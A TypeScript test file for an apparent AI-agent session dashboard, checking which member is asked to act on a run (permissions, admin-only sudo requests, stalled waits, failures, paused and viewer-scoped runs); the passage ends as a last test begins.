import { bareOrigin, deviceNeeds, edgeNotice, needsYou, needsYouConditions, waitingOn, type AttentionState, type NeedsYouID } from '@/lib/needs-you'
import { groupOf, presentRun } from '@/lib/status'
import type { Run, ServerEdge } from '@/lib/types'
import { createRootStore } from '@/store'
import { stateContextOf } from '@/store/selectors'
import { applyEvent, hydrate } from '@/store/sync'
import { toRecord, type RunRecord } from '@/store/runs'
import {
  alice,
  bob,
  fakeApi,
  pendingDevice,
  roomMessage,
  run,
  stateContext,
  workspace,
} from '@/test/fixtures'

const record = (over: Parameters<typeof run>[0] = {}): RunRecord => toRecord(run(over))

it.each(['tui', 'acp'] as const)('keeps actual requests ahead of a reported %s outcome', (mode) => {
  const parked = record({
    mode, acp: mode === 'acp', status: 'needs-attention', state: 'failed',
    reason: 'agent reported failure', outcome_unseen: true,
  })
  expect(needsYou(parked, stateContext())?.id).toBe('failed')
  expect(needsYou({
    ...parked, pending_inputs: [{ id: 'permission_1', session_id: 'session_1', kind: 'permission' }],
  }, stateContext())?.id).toBe('permission')
  expect(needsYou({
    ...parked, pending_inputs: [{ id: 'question_1', session_id: 'session_1', kind: 'question' }],
  }, stateContext())?.id).toBe('question')
  const success = { ...parked, state: 'finished' as const, reason: 'agent reported success' }
  expect(needsYou(success, stateContext())).toBeUndefined()
  expect(presentRun(success, stateContext())).toMatchObject({ state: 'ready', reason: 'Agent reported success' })
  const ready = { ...success, review: 'ready' as const }
  expect(needsYou(ready, stateContext())).toBeUndefined()
  for (const finished of [ready, { ...ready, status: 'completed' as const, state: undefined }, { ...ready, parent_run_id: 'run_0', detached: true }, { ...ready, review: 'later' as const }]) {
    const shown = presentRun(finished, stateContext())
    expect(shown).toMatchObject({ state: 'ready' })
    expect(shown.needsYou).toBeUndefined()
    expect(groupOf(shown)).toBe('review')
  }
  const subsession = presentRun({ ...ready, parent_run_id: 'run_0' }, stateContext())
  expect(subsession).toMatchObject({ state: 'reported' })
  expect(groupOf(subsession)).toBe('finished')
  expect(needsYou({ ...ready, pending_inputs: [{ id: 'question_1', session_id: 'session_1', kind: 'question' }] }, stateContext())?.id).toBe('question')
})

it("asks an admin to answer a sudo request only where they administer the run's workspace", () => {
  const sudo = record({ member_id: bob.id, pending_inputs: [{ id: 'sudo-1', session_id: 'aether-sudo', kind: 'permission', title: 'Run as root in /workspace: id' }] })
  const viewing = (role: 'admin' | 'collaborator') => stateContext({
    viewerID: alice.id, viewerRole: 'admin', workspaces: { [workspace.id]: { ...workspace, role } },
  })
  expect(needsYou(sudo, viewing('admin'))?.id).toBe('sudo')
  expect(needsYou(sudo, viewing('collaborator'))).toBeUndefined()
})

const rows: {
  id: NeedsYouID
  run: RunRecord
  ctx: Parameters<typeof stateContext>[0]
  reason: string
  state?: AttentionState
}[] = [
  {
    id: 'sudo',
    run: record({ pending_inputs: [{ id: 'sudo-1', session_id: 'aether-sudo', kind: 'permission', title: 'Run as root in /workspace: apt-get install -y jq' }] }),
    ctx: {},
    reason: 'Permission requested',
  },
  {
    id: 'permission',
    run: record({ pending_inputs: [{ id: 'request_1', session_id: 's', kind: 'permission' }] }),
    ctx: {},
    reason: 'Permission: answer in the terminal',
  },
  {
    id: 'question',
    run: record({ pending_inputs: [{ id: 'request_1', session_id: 's', kind: 'question' }] }),
    ctx: {},
    reason: 'Question: answer in the terminal',
  },
  {
    id: 'queued-message',
    run: record({ member_id: bob.id }),
    ctx: {
      roomStatus: {
        run_1: {
          workspace_id: 'wsp_1',
          run_id: 'run_1',
          protected: false,
          watchers: [],
          queued_steers: 1,
          controller: { member_id: alice.id, connected: true, acquired_at: '2026-08-14T10:00:00Z' },
        },
      },
      roomMessages: {
        run_1: [roomMessage({ actor_id: bob.id, actor_display_name: 'Bob', kind: 'steer_request', state: 'queued' })],
      },
    },
    reason: 'Bob sent a message, approve to deliver',
  },
  {
    id: 'room-question',
    run: record(),
    ctx: { roomMessages: { run_1: [roomMessage({ actor_id: bob.id, kind: 'question', body: 'which port?' })] } },
    reason: 'Bob asked you: which port?',
  },
  {
    id: 'disconnected',
    run: record({ status: 'needs-attention', state: 'disconnected', reason: 'enhanced session failed: acphost: initialize: EOF' }),
    ctx: {},
    reason: 'Enhanced could not start: acphost: initialize: EOF',
    state: 'disconnected',
  },
  {
    id: 'blocked',
    run: record({ status: 'needs-attention', state: 'needs-you', reason: 'blocked: no database access' }),
    ctx: {},
    reason: 'Blocked: no database access',
  },
  {
    id: 'needs-input',
    run: record({ mode: 'acp', acp: true, status: 'needs-attention', state: 'needs-you', reason: 'needs input: Which database?' }),
    ctx: {},
    reason: 'Agent asks: Which database?',
  },
  {
    id: 'failed',
    run: record({
      mode: 'acp', acp: true, status: 'needs-attention', state: 'failed',
      reason: 'enhanced turn failed: acphost: session/prompt: EOF', outcome_unseen: true,
    }),
    ctx: {},
    reason: 'Turn failed: acphost: session/prompt: EOF',
    state: 'failed',
  },
]

describe('needs you conditions', () => {
  it('has one test row per condition', () => {
    expect(rows.map((row) => row.id).sort()).toEqual(needsYouConditions.map((c) => c.id).sort())
  })

  it.each(rows)('$id needs the member who can resolve it', ({ id, run: r, ctx, reason, state = 'needs-you' }) => {
    const context = stateContext(ctx)
    const hit = needsYou(r, context)
    expect(hit?.id).toBe(id)
    expect(hit?.reason(r, context)).toBe(reason)
    expect(presentRun(r, context)).toMatchObject({ state, reason })
  })

  it('asks the member in control of their own session about a held mail wake', () => {
    const wake = roomMessage({ kind: 'steer_request', state: 'queued', via: 'agent mail' })
    const context = stateContext({ roomMessages: { run_1: [wake, roomMessage({ id: 'own', kind: 'steer_request', state: 'queued' })] } })
    const controlled = record({ controller_member_id: alice.id })
    expect(needsYou(controlled, context)?.reason(controlled, context)).toBe('The agent has unread mail. Cloudfield will type a line telling it to read its inbox.')
    expect(needsYou(controlled, stateContext({ roomMessages: { run_1: [{ ...wake, via: undefined }] } }))).toBeUndefined()
  })

  it('needs nobody for a plain working run', () => {
    expect(needsYou(record(), stateContext())).toBeUndefined()
    expect(presentRun(record({ status: 'queued' }), stateContext()).state).toBe('working')
  })

  it("needs the owner for a standalone run's blocked report", () => {
    const blocked = record({ status: 'needs-attention', state: 'needs-you', reason: 'blocked: need database credentials' })
    expect(presentRun(blocked, stateContext())).toMatchObject({
      state: 'needs-you',
      reason: 'Blocked: need database credentials',
    })
  })

  // The same cases as the attention table in docs/failure-handling.md.
  it.each([
    ['a request', { state: 'needs-you' }, 'needs-input'],
    ['a disconnected agent', { state: 'disconnected' }, 'disconnected'],
    ['an unseen failure', { state: 'failed', outcome_unseen: true }, 'failed'],
    ['a seen failure', { state: 'failed' }, undefined],
    ['an unseen success', { state: 'finished', outcome_unseen: true }, undefined],
    ['a working session', { status: 'running', state: 'working' }, undefined],
    ['an idle session', { state: 'idle' }, undefined],
    ['a session waiting on its agents', { state: 'waiting-agents' }, undefined],
    ['a session waiting on a tool', { state: 'waiting-tools' }, undefined],
    ['a paused request', { state: 'needs-you', paused: true }, undefined],
    ['a paused disconnect', { state: 'disconnected', paused: true }, undefined],
    ['a usage limit Cloudfield resumes', { state: 'idle', reason: "Usage limit reached on Alice's account; moving to Bob's account" }, undefined],
    ['an interrupted Enhanced turn', { mode: 'acp', acp: true, state: 'needs-you', reason: 'turn interrupted' }, 'needs-input'],
    ['an Enhanced turn stopped short', { mode: 'acp', acp: true, state: 'needs-you', reason: 'turn ended: max_tokens' }, 'needs-input'],
    ['a cancelled Enhanced turn', { mode: 'acp', acp: true, state: 'idle', reason: 'turn cancelled' }, undefined],
    ['a usage limit Cloudfield cannot resume', { state: 'needs-you', reason: "Usage limit reached on Alice's account; no fallback has usage left" }, 'needs-input'],
    ['a Background request', { mode: 'headless', state: 'needs-you' }, 'needs-input'],
    ['a Background failure', { mode: 'headless', state: 'failed', outcome_unseen: true }, 'failed'],
    ["a subsession's request", { parent_run_id: 'run_parent', state: 'needs-you', reason: 'needs input: Which port?' }, 'needs-input'],
    ['a blocked report', { state: 'needs-you', reason: 'blocked: no database access' }, 'blocked'],
    ['a finished session with its outcome unseen', { status: 'failed', state: '', outcome_unseen: true }, undefined],
    ['a live session with no state', { state: '' }, undefined],
  ] satisfies [string, Partial<Run>, NeedsYouID | undefined][])('attention for %s: %s', (_, fields, want) => {
    expect(needsYou(record({ status: 'needs-attention', ...fields }), stateContext())?.id).toBe(want)
  })

  it.each([
    ['idle', 'agent idle', 'ended', 'Turn ended without a report'],
    ['waiting', 'turn ended without a report', 'ended', 'Turn ended without a report'],
    ['waiting', 'no update for 12m', 'ended', 'No update for 12m'],
    ['waiting', 'no update for 30m: two reviewers on the parser', 'ended', 'No update for 30m: two reviewers on the parser'],
    ['waiting-ci', 'no update for 30m: CI on PR 12', 'waiting-ci', 'No update for 30m: CI on PR 12'],
    ['waiting-agents', 'waiting for 2 child runs', 'waiting-agents', 'Waiting for 2 subsessions'],
    ['waiting-agents', 'waiting for 1 child run', 'waiting-agents', 'Waiting for 1 subsession'],
    ['idle', 'stalled: no output or file changes for 10m0s', 'ended', 'No output or file changes for 10m0s'],
    ['idle', 'turn cancelled', 'ended', 'Turn cancelled'],
    ['waiting-agents', 'waiting on 3 child runs', 'waiting-agents', 'waiting on 3 child runs'],
    ['waiting-agents', 'working in background: 2 tasks', 'waiting-agents', 'Working in background: 2 tasks'],
    ['waiting-ci', 'waiting for the PR checks', 'waiting-ci', 'waiting for the PR checks'],
    ['waiting-tools', '', 'waiting-tools', 'Waiting for a background process'],
    ['answered', 'explained the retry policy', 'answered', 'explained the retry policy'],
  ] as const)('never needs anyone for a %s session parked with %j', (state, reason, shownState, shown) => {
    for (const acp of [false, true]) {
      const parked = record({ mode: acp ? 'acp' : 'tui', acp, status: 'needs-attention', state, reason: reason || undefined })
      expect(needsYou(parked, stateContext())).toBeUndefined()
      expect(waitingOn(parked, stateContext())).toBeUndefined()
      expect(presentRun(parked, stateContext())).toMatchObject({ state: shownState, reason: shown })
    }
  })

  it.each([
    ['turn interrupted', 'Turn interrupted · reply to continue'],
    ['turn ended: max_tokens', 'Stopped: the reply reached its token limit · reply to continue'],
    [
      'wait broken: pr:o/r#12:checks resolved, but the agent was not woken',
      'Wait broken: pr:o/r#12:checks resolved, but the agent was not woken · reply to continue',
    ],
  ])('asks for a reply to continue an Enhanced session parked with %j', (reason, shown) => {
    const parked = record({ mode: 'acp', acp: true, status: 'needs-attention', state: 'needs-you', reason })
    const presented = presentRun(parked, stateContext())
    expect(presented).toMatchObject({ state: 'needs-you', reason: shown })
    expect(presented.needsYou?.action(parked)).toEqual({ kind: 'reply', label: 'Reply' })
  })

  it.each([
    [
      'wait broken: pr:acme/api#12:checks resolved: passed; the agent was told at 2026-11-29 03:12 UTC and started no turn',
      'Stalled: pr:acme/api#12:checks resolved: passed; the agent was told at 2026-11-29 03:12 UTC and started no turn · reply to continue',
    ],
    [
      'wait broken: mail from run-abc123 has been unread since 2026-11-29 03:12 UTC and started no turn',
      'Stalled: mail from run-abc123 has been unread since 2026-11-29 03:12 UTC and started no turn · reply to continue',
    ],
  ])('asks for a reply to a session stalled owed a wake with %j', (reason, shown) => {
    const parked = record({ status: 'needs-attention', state: 'needs-you', cause: 'wait-fault', stalled: 'owed-wake', reason })
    const presented = presentRun(parked, stateContext())
    expect(presented).toMatchObject({ state: 'needs-you', reason: shown })
    expect(presented.needsYou?.id).toBe('needs-input')
    expect(presented.needsYou?.action(parked)).toEqual({ kind: 'reply', label: 'Reply' })
  })

  it('leaves a reason that says what to do as it is, and offers no reply behind a turn with no progress', () => {
    const ready = record({
      status: 'needs-attention', state: 'needs-you', cause: 'wait-fault', stalled: 'ready-not-queued',
      reason: 'wait broken: a pull request this session waits on can merge and is not queued: merge or queue it',
    })
    expect(presentRun(ready, stateContext()).reason).toBe('Stalled: a pull request this session waits on can merge and is not queued: merge or queue it')
    expect(presentRun(ready, stateContext()).needsYou?.action(ready)).toEqual({ kind: 'reply', label: 'Reply' })
    const behind = record({
      status: 'needs-attention', state: 'needs-you', cause: 'stall', stalled: 'message-behind-turn',
      reason: 'wait broken: a message has waited since 2026-11-29 03:12 UTC behind a turn that shows no progress: interrupt the turn, or wait for it',
    })
    expect(presentRun(behind, stateContext()).reason).toBe('Stalled: a message has waited since 2026-11-29 03:12 UTC behind a turn that shows no progress: interrupt the turn, or wait for it')
    expect(presentRun(behind, stateContext()).needsYou?.action(behind)).toEqual({ kind: 'open', label: 'Open' })
  })

  it('reads a reason that names its rule as that stall on a record read without stalled', () => {
    const behind = record({ status: 'needs-attention', state: 'needs-you', cause: 'stall', reason: 'wait broken: a message has waited since 2026-11-29 03:12 UTC behind a turn that shows no progress: interrupt the turn, or wait for it' })
    expect(presentRun(behind, stateContext()).reason).toBe('Stalled: a message has waited since 2026-11-29 03:12 UTC behind a turn that shows no progress: interrupt the turn, or wait for it')
    expect(presentRun(behind, stateContext()).needsYou?.action(behind)).toEqual({ kind: 'open', label: 'Open' })
  })

  it('neither asks for nor offers a reply a Background session or an unknown rule cannot use', () => {
    const reason = 'wait broken: mail from run-abc123 has been unread since 2026-11-29 03:12 UTC and started no turn'
    const background = record({ mode: 'headless', status: 'needs-attention', state: 'needs-you', cause: 'wait-fault', stalled: 'owed-wake', reason })
    expect(presentRun(background, stateContext()).reason).toBe('Stalled: mail from run-abc123 has been unread since 2026-11-29 03:12 UTC and started no turn')
    expect(presentRun(background, stateContext()).needsYou?.action(background)).toEqual({ kind: 'open', label: 'Open' })
    const later = record({ status: 'needs-attention', state: 'needs-you', cause: 'wait-fault', stalled: 'some-later-rule', reason: 'wait broken: the deploy is held: approve it in the console' })
    expect(presentRun(later, stateContext()).reason).toBe('Stalled: the deploy is held: approve it in the console')
    expect(presentRun(later, stateContext()).needsYou?.action(later)).toEqual({ kind: 'open', label: 'Open' })
  })

  it('takes stalled from a run.status event and drops it with the next one', () => {
    const store = createRootStore()
    store.setState({ runs: { run_1: record({ status: 'needs-attention', state: 'waiting-agents', status_seq: 1 }) } })
    const reason = 'wait broken: mail from run-abc123 has been unread since 2026-11-29 03:12 UTC and started no turn'
    store.getState().applyRunStatus('run_1', { to: 'needs-attention', state: 'needs-you', cause: 'wait-fault', stalled: 'owed-wake', reason, status_seq: 2 }, '2026-11-29T03:22:00Z')
    expect(store.getState().runs.run_1.stalled).toBe('owed-wake')
    expect(store.getState().runs.run_1.stateChangedAt).toBe('2026-11-29T03:22:00Z')
    store.getState().applyRunStatus('run_1', { to: 'running', state: 'working', cause: 'turn', status_seq: 3 }, '2026-11-29T03:30:00Z')
    expect(store.getState().runs.run_1.stalled).toBeUndefined()
  })

  it('ages a request from the server\'s opening of the oldest one left, read again once that one is answered', async () => {
    const a = { id: 'permission_a', session_id: 'session_1', kind: 'permission' as const }
    const b = { id: 'permission_b', session_id: 'session_1', kind: 'permission' as const }
    let served = run({ status: 'running', state: 'needs-you', status_seq: 1, status_changed_at: '2026-11-29T09:00:00Z', pending_inputs: [a, b], needs_you_since: '2026-11-29T10:00:00Z' })
    const client = fakeApi({ runList: vi.fn(async () => ({ runs: [served] })), runGet: vi.fn(async () => served) })
    const store = createRootStore()
    await hydrate(store, client)
    const since = () => {
      const ctx = stateContextOf(store.getState(), Date.now())
      const current = store.getState().runs.run_1
      return needsYou(current, ctx)?.since(current, ctx)
    }
    expect(since()).toBe('2026-11-29T10:00:00Z')
    // The field follows the requests, not the state: a disconnect leaves the permission its age.
    store.getState().applyRunStatus('run_1', { to: 'running', state: 'disconnected', cause: 'disconnect', status_seq: 2 }, '2026-11-29T10:30:00Z')
    expect(since()).toBe('2026-11-29T10:00:00Z')
    const late = served
    served = { ...served, status_seq: 2, pending_inputs: [b], needs_you_since: '2026-11-29T10:20:00Z' }
    await applyEvent(store, { id: 'evt_input', seq: 0, time: '2026-11-29T10:25:00Z', workspace_id: served.workspace_id, run_id: 'run_1', actor_id: '', type: 'run.input', payload: { pending_inputs: [b] } }, client)
    expect(store.getState().runs.run_1.pending_inputs).toEqual([b])
    await vi.waitFor(() => expect(since()).toBe('2026-11-29T10:20:00Z'))
    // A read from before A was answered, landing late, still lists it with A's time.
    store.getState().upsertRun({ ...late, status_seq: 2 })
    expect(since()).toBe('2026-11-29T10:20:00Z')
  })

  describe('a request\'s time, keyed as the server keys it', () => {
    const input = (session: string, id: string, kind: 'permission' | 'question' = 'permission') => ({ id, session_id: session, kind })
    const inputEvent = (pending: ReturnType<typeof input>[], time = '2026-11-29T10:00:00Z') =>
      ({ id: 'evt_input', seq: 0, time, workspace_id: workspace.id, run_id: 'run_1', actor_id: '', type: 'run.input', payload: { pending_inputs: pending } })
    async function served(first: Parameters<typeof run>[0]) {
      const read = { current: run(first) }
      const client = fakeApi({ runList: vi.fn(async () => ({ runs: [read.current] })), runGet: vi.fn(async () => read.current) })
      const store = createRootStore()
      await hydrate(store, client)
      const since = () => {
        const ctx = stateContextOf(store.getState(), Date.now())
        const current = store.getState().runs.run_1
        return needsYou(current, ctx)?.since(current, ctx)
      }
      return { read, client, store, since }
    }

    it('tells apart two agent sessions\' requests of one id, and dates a request that opens again anew', async () => {
      const s1 = input('session_1', 'permission-1')
      const s2 = input('session_2', 'permission-1')
      const { read, client, store, since } = await served({ status: 'running', state: 'needs-you', status_seq: 1, pending_inputs: [s1, s2], needs_you_since: '2026-11-29T09:00:00Z' })
      expect(since()).toBe('2026-11-29T09:00:00Z')
      read.current = { ...read.current, pending_inputs: [s2], needs_you_since: '2026-11-29T09:50:00Z' }
      await applyEvent(store, inputEvent([s2]), client)
      await vi.waitFor(() => expect(since()).toBe('2026-11-29T09:50:00Z'))
      read.current = { ...read.current, pending_inputs: [], needs_you_since: undefined }
      await applyEvent(store, inputEvent([]), client)
      read.current = { ...read.current, pending_inputs: [s2], needs_you_since: '2026-11-29T10:30:00Z' }
      await applyEvent(store, inputEvent([s2], '2026-11-29T10:30:00Z'), client)
      await vi.waitFor(() => expect(since()).toBe('2026-11-29T10:30:00Z'))
    })

    it('keeps a request\'s time over a read from before it opened', async () => {
      const p = input('session_1', 'permission-1')
      const { store, since } = await served({ status: 'running', state: 'needs-you', status_seq: 1, pending_inputs: [p], needs_you_since: '2026-11-29T09:50:00Z' })
      store.getState().upsertRun(run({ status: 'running', state: 'working', status_seq: 1, status_changed_at: '2026-11-29T09:00:00Z' }))
      expect(since()).toBe('2026-11-29T09:50:00Z')
    })

    it('applies a request that replaces an undated one at once, and dates it from the read behind it', async () => {
      const question = input('session_1', 'question-1', 'question')
      const permission = input('session_1', 'permission-1')
      const { read, client, store, since } = await served({ status: 'running', state: 'needs-you', status_seq: 1, status_changed_at: '2026-11-29T09:00:00Z', pending_inputs: [question] })
      let answer: (value: Run) => void = () => {}
      vi.mocked(client.runGet).mockImplementation(() => new Promise((resolve) => { answer = resolve }))
      vi.mocked(client.runList).mockImplementation(() => new Promise((resolve) => { answer = (value) => resolve({ runs: [value] }) }))
      await applyEvent(store, inputEvent([permission]), client)
      expect(store.getState().runs.run_1.pending_inputs).toEqual([permission])
      expect(since()).toBeUndefined()
      answer({ ...read.current, pending_inputs: [permission], needs_you_since: '2026-11-29T09:40:00Z' })
      await vi.waitFor(() => expect(since()).toBe('2026-11-29T09:40:00Z'))
    })

    it('reads a session that resumes with a request open, whose paused read had no time', async () => {
      const p = input('session_1', 'permission-1')
      const { read, client, store, since } = await served({ status: 'running', state: 'needs-you', status_seq: 1, status_changed_at: '2026-11-29T09:00:00Z', pending_inputs: [p], paused: true })
      read.current = { ...read.current, paused: false, needs_you_since: '2026-11-29T09:30:00Z' }
      await applyEvent(store, { id: 'evt_resume', seq: 0, time: '2026-11-29T10:00:00Z', workspace_id: workspace.id, run_id: 'run_1', actor_id: '', type: 'workspace.timeline', payload: { kind: 'resume' } }, client)
      await vi.waitFor(() => expect(since()).toBe('2026-11-29T09:30:00Z'))
    })

    it('dates a sudo row only from a time read with its own requests', () => {
      const question = input('session_1', 'question-1', 'question')
      const sudo = { id: 'sudo-1', session_id: 'aether-sudo', kind: 'permission' as const, title: 'Run as root in /workspace: id' }
      const admin = stateContext({ viewerID: alice.id, viewerRole: 'admin', workspaces: { [workspace.id]: { ...workspace, role: 'admin' } } })
      const both = record({ member_id: bob.id, status: 'running', state: 'needs-you', pending_inputs: [question, sudo], needs_you_since: '2026-11-29T09:00:00Z' })
      expect(needsYou(both, admin)?.id).toBe('sudo')
      expect(needsYou(both, admin)?.since(both, admin)).toBeUndefined()
      const alone = { ...record({ member_id: bob.id, status: 'running', state: 'needs-you', pending_inputs: [sudo], needs_you_since: '2026-11-29T09:55:00Z' }), pending_inputs: [sudo, question] }
      expect(needsYou(alone, admin)?.since(alone, admin)).toBe('2026-11-29T09:55:00Z')
    })
  })

  it('keeps stalled from an applied status event over an older read', () => {
    const store = createRootStore()
    store.setState({ runs: { run_1: record({ status: 'needs-attention', state: 'needs-you', cause: 'wait-fault', stalled: 'owed-wake', reason: 'wait broken: a Cloudfield notice arrived at 2026-11-29 03:12 UTC and started no turn', status_seq: 3 }) } })
    store.getState().upsertRun(run({ status: 'needs-attention', state: 'waiting-agents', status_seq: 2 }))
    expect(store.getState().runs.run_1.stalled).toBe('owed-wake')
  })

  it('ages a request on a server without needs_you_since from the state change, whatever status event follows', () => {
    const store = createRootStore()
    const turn = '2026-11-29T10:00:00Z'
    const permission = { id: 'permission_1', session_id: 'session_1', kind: 'permission' as const }
    store.setState({ runs: { run_1: { ...record({ status: 'running', state: 'working', status_seq: 1, pending_inputs: [permission] }), stateChangedAt: turn } } })
    store.getState().applyRunStatus('run_1', { to: 'running', state: 'needs-you', cause: 'human', status_seq: 2 }, '2026-11-29T10:40:00Z')
    const asking = store.getState().runs.run_1
    expect(asking).not.toHaveProperty('needs_you_since')
    expect(needsYou(asking, stateContext())?.since(asking, stateContext())).toBe(turn)
  })

  it('ages a need with no request open from its state change', () => {
    const parked = { ...record({ status: 'needs-attention', state: 'needs-you', reason: 'needs input: which port?' }), stateChangedAt: '2026-11-29T03:00:00Z' }
    expect(needsYou(parked, stateContext())?.since(parked, stateContext())).toBe('2026-11-29T03:00:00Z')
  })

  it('reads a broken wait the server does not call stalled as before', () => {
    const reason = 'wait broken: pr:o/r#12:checks resolved, but the agent was not woken'
    const old = record({ status: 'needs-attention', state: 'needs-you', cause: 'wait-fault', reason })
    expect(old).not.toHaveProperty('stalled')
    expect(presentRun(old, stateContext()).reason).toBe('Wait broken: pr:o/r#12:checks resolved, but the agent was not woken · reply to continue')
    expect(needsYou(old, stateContext())?.action(old)).toEqual({ kind: 'reply', label: 'Reply' })
  })

  it.each([
    ['running', 'working'],
    ['needs-attention', 'answered'],
    ['needs-attention', 'waiting-ci'],
  ] as const)('never needs anyone for a %s %s session', (status, state) => {
    expect(needsYou(record({ status, state, reason: 'explained the retry policy' }), stateContext())).toBeUndefined()
  })

  it.each([
    ['condition', 'pr:o/r#12:checks: open, 3 checks running'],
    ['source_unknown', 'pr:o/r#12:checks: status unknown'],
    ['system_fault', 'pr:o/r#12:checks: error, waking the agent'],
    ['system_fault', 'cannot read pr:o/r#12:checks for over 1h, so the agent will not be woken'],
    ['unverified', undefined],
  ] as const)('leaves a %s wait out of Needs you until the server parks it there (%j)', (kind, detail) => {
    for (const state of ['waiting-agents', 'waiting-ci', 'waiting-tools'] as const) {
      const parked = record({ status: 'needs-attention', state, reason: 'CI on #12', wait: { kind, detail, error: 'gh: HTTP 502' } })
      expect(needsYou(parked, stateContext())).toBeUndefined()
      expect(presentRun(parked, stateContext()).state).toBe(state)
    }
    const broken = record({
      status: 'needs-attention', state: 'needs-you', cause: 'wait-fault',
      reason: 'wait broken: pr:o/r#12:checks resolved, but the agent was not woken',
      wait: { kind: 'system_fault', detail: 'pr:o/r#12:checks resolved, but the agent was not woken', error: 'deliver wake: session closed' },
    })
    expect(needsYou(broken, stateContext())?.id).toBe('needs-input')
  })

  it.each([
    "account share revoked: Alice revoked access to their account; the session is on Bob's account and its conversation could not be restored: resume failed",
    'login share revoked: Alice turned use for shares off for login work; no other account can run claude',
  ])('shows why a session on a revoked account or login stopped: %s', (reason) => {
    const parked = record({ status: 'needs-attention', state: 'needs-you', reason })
    expect(needsYou(parked, stateContext())?.id).toBe('needs-input')
    expect(presentRun(parked, stateContext()).reason).not.toBe('Open the session to see its request')
  })

  it("labels a disconnected agent with the server's reason", () => {
    const parked = record({ status: 'needs-attention', state: 'disconnected', reason: "enhanced session ended: the agent's ACP server exited with code 1" })
    expect(presentRun(parked, stateContext())).toMatchObject({ state: 'disconnected', reason: "Agent disconnected: the agent's ACP server exited with code 1" })
    expect(presentRun({ ...parked, reason: 'agent exited 1' }, stateContext()).reason).toBe('Agent exited with code 1')
  })

  it.each(['agent idle', 'turn cancelled', 'turn interrupted', 'turn ended: refusal', 'needs input: Which database?'])(
    'does not need anyone while an Enhanced session is running after %s',
    (reason) => {
      const running = record({ mode: 'acp', acp: true, status: 'running', state: 'working', reason })
      expect(needsYou(running, stateContext())).toBeUndefined()
      expect(presentRun(running, stateContext()).state).toBe('working')
    },
  )

  it("does not need a member other than the owner for the agent's question", () => {
    const asking = record({ mode: 'acp', acp: true, status: 'needs-attention', state: 'needs-you', reason: 'needs input: Which database?' })
    const ctx = stateContext({ viewerID: bob.id, viewerRole: bob.role })
    expect(needsYou(asking, ctx)).toBeUndefined()
    expect(presentRun(asking, ctx)).toEqual({ state: 'waiting', reason: 'Waiting for Alice' })
  })

  it("shows a paused run as Paused, not the agent's question", () => {
    const asking = record({ mode: 'acp', acp: true, status: 'needs-attention', state: 'needs-you', reason: 'needs input: Which database?' })
    expect(presentRun(asking, stateContext({ pausedRuns: { [asking.id]: true } }))).toEqual({ state: 'paused', reason: 'Paused' })
  })

  it.each([
    ['permission', 'Permission requested'],
    ['question', 'Question from the agent'],
  ] as const)('gives no terminal instruction for an enhanced session\'s %s', (kind, reason) => {
    const enhanced = record({ mode: 'acp', acp: true, pending_inputs: [{ id: 'r1', session_id: 's1', kind }] })
    expect(presentRun(enhanced, stateContext())).toMatchObject({ state: 'needs-you', reason })
  })

  it('treats a Background run the server drives over ACP as Enhanced', () => {
    const background = record({ mode: 'headless', acp: true, pending_inputs: [{ id: 'r1', session_id: 's1', kind: 'permission' }] })
    const shown = presentRun(background, stateContext())
    expect(shown.reason).toBe('Permission requested')
    expect(shown.needsYou?.action(background)).toEqual({ kind: 'open', label: 'Answer' })
  })

  it.each([
    [{ pending_inputs: [{ id: 'r1', session_id: 's1', kind: 'question' }] }, 'Open terminal'],
    [{ acp: true, pending_inputs: [{ id: 'r1', session_id: 's1', kind: 'question' }] }, 'Answer'],
    [{ status: 'needs-attention', state: 'needs-you', reason: 'needs input: Which port?' }, 'Reply'],
    [{ mode: 'headless', status: 'needs-attention', state: 'needs-you', reason: 'needs input: Which port?' }, 'Open'],
    [{ status: 'needs-attention', state: 'needs-you', reason: "Usage limit reached on Alice's account; no fallback has usage left" }, 'Open'],
    [{ status: 'needs-attention', state: 'failed', outcome_unseen: true }, 'Review'],
  ] satisfies [Partial<Run>, string][])('gives %o the primary action %s', (fields, label) => {
    const shown = record(fields)
    expect(needsYou(shown, stateContext())?.action(shown).label).toBe(label)
  })

  it('shows a request that has not loaded as a plain Needs you', () => {
    const parked = record({ status: 'needs-attention', state: 'needs-you', reason: 'agent idle' })
    const shown = presentRun(parked, stateContext())
    expect(shown).toMatchObject({ state: 'needs-you', reason: 'Open the session to see its request' })
    expect(shown.needsYou?.action(parked)).toEqual({ kind: 'open', label: 'Open' })
  })
})

describe('viewer scoping', () => {
  const bobViewing = { viewerID: bob.id, viewerRole: bob.role }

  it("shows another member's waiting run as Waiting, waiting for its owner", () => {
    const stopped = record({ status: 'needs-attention', state: 'needs-you', reason: 'needs input: Which port?' })
    const ctx = stateContext(bobViewing)
    expect(needsYou(stopped, ctx)).toBeUndefined()
    expect(waitingOn(stopped, ctx)).toBe(alice.id)
    expect(presentRun(stopped, ctx)).toEqual({ state: 'waiting', reason: 'Waiting for Alice' })
  })

  it('names a waiting run by the member its owner was merged into', () => {
    const stopped = record({ status: 'needs-attention', state: 'needs-you', member_id: 'mem_old' })
    const ctx = stateContext({ ...bobViewing, mergedInto: { mem_old: alice.id } })
    expect(presentRun(stopped, ctx).reason).toBe('Waiting for Alice (merged)')
  })

  it("leaves another member's unreviewed finish Completed", () => {
    const finished = record({ status: 'completed', outcome_unseen: true })
    expect(presentRun(finished, stateContext(bobViewing))).toEqual({ state: 'completed', reason: 'Finished' })
  })

  it('needs the terminal controller for a permission on a run they hold', () => {
    const ctx = stateContext({
      ...bobViewing,
      roomStatus: {
        run_1: {
          workspace_id: 'wsp_1',
          run_id: 'run_1',
          protected: false,
          watchers: [],
          queued_steers: 0,
          controller: { member_id: bob.id, connected: true, acquired_at: '2026-08-14T10:00:00Z' },
        },
      },
    })
    expect(needsYou(record({ pending_inputs: [{ id: 'request_1', session_id: 's', kind: 'permission' }] }), ctx)?.id).toBe('permission')
  })

  it("shows a controller the requests on another member's run before the room loads", () => {
    const held = (pending: 'permission' | 'question', controller: string) =>
      record({
        mode: 'acp',
        controller_member_id: controller,
        pending_inputs: [{ id: 'req_1', session_id: 'sess_1', kind: pending }],
      })
    const ctx = stateContext(bobViewing)
    expect(needsYou(held('permission', bob.id), ctx)?.id).toBe('permission')
    expect(needsYou(held('question', bob.id), ctx)?.id).toBe('question')

    // The snapshot names the current holder over a room status read earlier.
    const stale = stateContext({
      ...bobViewing,
      roomStatus: {
        run_1: {
          workspace_id: 'wsp_1',
          run_id: 'run_1',
          protected: false,
          watchers: [],
          queued_steers: 0,
          controller: { member_id: bob.id, connected: true, acquired_at: '2026-08-14T10:00:00Z' },
        },
      },
    })
    expect(needsYou(held('permission', ''), stale)).toBeUndefined()
  })

  it("does not ask the owner to answer their own room question", () => {
